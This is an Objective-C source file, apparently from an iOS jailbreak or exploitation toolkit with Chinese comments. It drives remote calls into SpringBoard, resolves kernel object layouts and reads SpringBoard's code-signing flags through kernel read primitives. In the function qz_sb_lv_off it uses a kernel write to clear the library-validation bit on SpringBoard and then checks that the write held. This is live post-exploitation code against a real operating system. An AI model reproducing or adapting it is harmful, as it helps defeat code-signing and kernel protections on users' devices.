#import <Foundation/Foundation.h>
#import "remotecall.h"
#import "rc_compat.h"
#import "demo_target.h"
#import "bulk_session_lease.h"
#import "duo_milestone.h"
#import "duo_worker_io.h"
#import "krw.h"
#import "libkrw.h"

// Duo 流程的 worker IO 打开/关闭（qz_duo_run / qz_duo_selfcheck 共用）
static BOOL qz_duo_worker_open(RCDuoWorkerIO *io) {
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    memset(io, 0, sizeof(*io));
    io->fd = -1;
    NSError *error = nil;
    if (!RCDuoWorkerIOConnect(io, NULL, &error)) {
        printf("[rcx] duo worker connect 失败: %s\n",
               error ? error.localizedDescription.UTF8String : "?");
        fflush(stdout);
        return NO;
    }
    if (!tx_duo_attach_worker_io(io, &error)) {
        printf("[rcx] duo worker attach 失败: %s\n",
               error ? error.localizedDescription.UTF8String : "?");
        fflush(stdout);
        if (io->fd >= 0) {
            RCDuoWorkerIOQuiesce(io, NULL);
            RCDuoWorkerIOClose(io);
            io->fd = -1;
        }
        return NO;
    }
    return YES;
}

static void qz_duo_worker_close(RCDuoWorkerIO *io) {
    tx_duo_detach_worker_io();
    if (io->fd >= 0 && !tx_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(io, NULL);
        RCDuoWorkerIOClose(io);
    }
    io->fd = -1;
}

static int qz_duo_run(void) {
    RCDuoWorkerIO io;
    if (!qz_duo_worker_open(&io)) return -13;
    NSError *error = nil;
    BOOL passed = tx_duo_remote_call(^(NSInteger stage) {
        printf("[rcx] stage=%ld\n", (long)stage);
        fflush(stdout);
    }, ^(NSString *line) {
        printf("[rcx] %s\n", line.UTF8String);
        fflush(stdout);
    }, &error);
    qz_duo_worker_close(&io);
    if (!passed) {
        printf("[rcx] duo 失败: %s\n", error ? error.localizedDescription.UTF8String : "?");
        fflush(stdout);
    }
    return passed ? 0 : -12;
}

// 自检：目标布局解析（SpringBoard 进程 + Duo layout）。返回 SpringBoard pid，负数=失败
int qz_target_layout_check(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[selfcheck] 目标解析失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    pid_t sb = RCDemoPIDForName("SpringBoard");
    printf("[selfcheck] 目标解析 OK target=%lu va_bits=%u SpringBoard=%d\n",
           (unsigned long)L->target, L->kernel_va_bits, (int)sb);
    fflush(stdout);
    return sb > 0 ? (int)sb : -8;
}

// 自检：Duo 远程调用（tx_duo_getpid）。nonmain=0 主线程（+ live pump 路径，已验证），
// nonmain=1 线程表第二个线程（不挂主线程，Cyanide targetNonMain 选法）。
int qz_duo_selfcheck_mode(int nonmain) {
    RCDuoWorkerIO io;
    if (!qz_duo_worker_open(&io)) return -21;
    NSError *error = nil;
    pid_t pid = 0;
    tx_log_block_t lg = ^(NSString *line) {
        printf("[rcx] %s\n", line.UTF8String);
        fflush(stdout);
    };
    BOOL ok = nonmain ? tx_duo_getpid_nonmain(&pid, lg, &error)
                      : tx_duo_getpid(&pid, lg, &error);
    qz_duo_worker_close(&io);
    printf("[selfcheck] duo getpid mode=%s ok=%d pid=%d err=%s\n",
           nonmain ? "nonmain" : "main", ok ? 1 : 0, (int)pid,
           error ? error.localizedDescription.UTF8String : "-");
    fflush(stdout);
    if (!ok || pid <= 0) return -22;
    return (int)pid;
}

int qz_duo_selfcheck(void) { return qz_duo_selfcheck_mode(0); }
int qz_duo_selfcheck_nonmain(void) { return qz_duo_selfcheck_mode(1); }

int qz_term_overlay_run(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[rcx] 布局解析失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    printf("[rcx] 布局 OK: target=%lu va_bits=%u pid_hash=0x%llx lockRet=0x%llx spill=%d excAction=%u\n",
           (unsigned long)L->target, L->kernel_va_bits,
           (unsigned long long)L->pid_hash_descriptor,
           (unsigned long long)L->tro_lock_return,
           L->tro_spill_from_fp, L->exception_action_size);
    fflush(stdout);
    if (L->target == RCDemoTargetDuo) {
        printf("[rcx] 走 Duo(42-bit) 路线\n");
        fflush(stdout);
        return qz_duo_run();
    }
    if (!rc_compat_init()) { printf("[rcx] rc_compat_init 失败\n"); fflush(stdout); return -10; }
    if (!RCBulkSessionBegin(&e)) {
        printf("[rcx] bulk session begin 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -11;
    }
    int st = rc_run(^(NSInteger stage) {
        printf("[rcx] stage=%ld\n", (long)stage);
        fflush(stdout);
    });
    RCBulkSessionEnd(&e);
    printf("[rcx] rc_run 返回 %d\n", st);
    fflush(stdout);
    return st;
}

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

int qz_sb_probe(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[probe] 布局失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    pid_t sb = RCDemoPIDForName("SpringBoard");
    printf("[probe] SpringBoard pid=%d\n", sb);
    fflush(stdout);
    uint64_t proc = 0;
    if (sb <= 0 || !RCDemoResolveProcByPID(sb, &proc, &e)) {
        printf("[probe] 解析 proc 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -10;
    }
    uint64_t ro = 0;
    tx_kreadbuf(proc + L->proc_ro, &ro, 8);
    printf("[probe] proc=0x%llx proc_ro=0x%llx\n", (unsigned long long)proc, (unsigned long long)ro);
    uint32_t selfcs = 0;
    int cr = csops(getpid(), 0, &selfcs, 4);
    printf("[probe] self csops=%d cs=0x%08x\n", cr, selfcs);
    uint32_t w[64];
    memset(w, 0, sizeof(w));
    tx_kreadbuf(ro, w, sizeof(w));
    for (int i = 0; i < 64; ++i) {
        printf("[probe] ro+0x%02x = 0x%08x%s\n", i * 4, w[i],
               (w[i] & 0x04000000u) ? "  <== CS_PLATFORM_BINARY" : "");
    }
    fflush(stdout);
    return 0;
}

int qz_sb_lv_off(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) { printf("[lvoff] 布局失败\n"); return -9; }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (!L) return -9;
    pid_t sb = RCDemoPIDForName("SpringBoard");
    uint64_t proc = 0;
    if (sb <= 0 || !RCDemoResolveProcByPID(sb, &proc, &e)) { printf("[lvoff] SB proc 失败\n"); return -10; }
    uint64_t ro = 0;
    tx_kreadbuf(proc + L->proc_ro, &ro, 8);
    uint64_t v = 0;
    tx_kreadbuf(ro + 0x24, &v, 8);
    printf("[lvoff] sb proc=0x%llx ro=0x%llx csflags=0x%08x REQUIRE_LV=%d\n",
           (unsigned long long)proc, (unsigned long long)ro, (uint32_t)v,
           ((uint32_t)v >> 13) & 1);
    fflush(stdout);
    if (!((uint32_t)v & 0x2000u)) { printf("[lvoff] 没有 REQUIRE_LV，无需改\n"); return 0; }
    uint64_t nv = v & ~0x2000ULL;
    int w = kwrite64_exact(ro + 0x24, nv);
    uint64_t chk = 0;
    tx_kreadbuf(ro + 0x24, &chk, 8);
    printf("[lvoff] write rc=%d want=0x%08x readback=0x%08x %s\n", w, (uint32_t)nv,
           (uint32_t)chk, (chk == nv) ? "OK" : "FAIL");
    fflush(stdout);
    return (chk == nv) ? 0 : -11;
}
